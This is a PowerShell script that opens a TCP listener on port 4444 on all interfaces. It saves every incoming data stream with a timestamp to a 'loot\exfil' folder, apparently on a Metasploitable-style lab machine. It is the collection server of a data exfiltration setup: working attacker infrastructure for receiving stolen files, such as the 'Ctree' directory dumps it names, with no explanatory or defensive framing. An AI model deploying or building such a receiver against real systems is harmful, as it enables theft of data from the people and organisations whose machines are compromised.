param(
    [string]$BindIp = '0.0.0.0',
    [int]$Port = 4444,
    [string]$OutDir = 'E:\METASPLOTIABLE\loot\exfil'
)
$ErrorActionPreference = 'Continue'
New-Item -ItemType Directory -Force -Path $OutDir | Out-Null
$log = Join-Path $OutDir 'server.log'
Add-Content -Path $log -Value "=== server start $(Get-Date -Format s) bind ${BindIp}:$Port ==="
$listener = New-Object System.Net.Sockets.TcpListener([System.Net.IPAddress]::Parse($BindIp), $Port)
try {
    $listener.Start()
} catch {
    Add-Content -Path $log -Value "$(Get-Date -Format s) LISTEN FAILED: $_"
    exit 1
}
Add-Content -Path $log -Value "$(Get-Date -Format s) listening on ${BindIp}:$Port"
while ($true) {
    try {
        $client = $listener.AcceptTcpClient()
        $remote = $client.Client.RemoteEndPoint.ToString()
        Add-Content -Path $log -Value "$(Get-Date -Format s) CONNECT from $remote"
        $stream = $client.GetStream()
        $ms = New-Object System.IO.MemoryStream
        $buf = New-Object byte[] 8192
        while (($n = $stream.Read($buf, 0, $buf.Length)) -gt 0) { $ms.Write($buf, 0, $n) }
        $data = $ms.ToArray()
        $fn = Join-Path $OutDir ("Ctree_{0}.txt" -f (Get-Date -Format 'yyyyMMdd-HHmmss'))
        [System.IO.File]::WriteAllBytes($fn, $data)
        Add-Content -Path $log -Value "$(Get-Date -Format s) RECV $($data.Length) bytes -> $fn"
        $client.Close()
    } catch {
        Add-Content -Path $log -Value "$(Get-Date -Format s) ERROR: $_"
        Start-Sleep -Seconds 1
    }
}
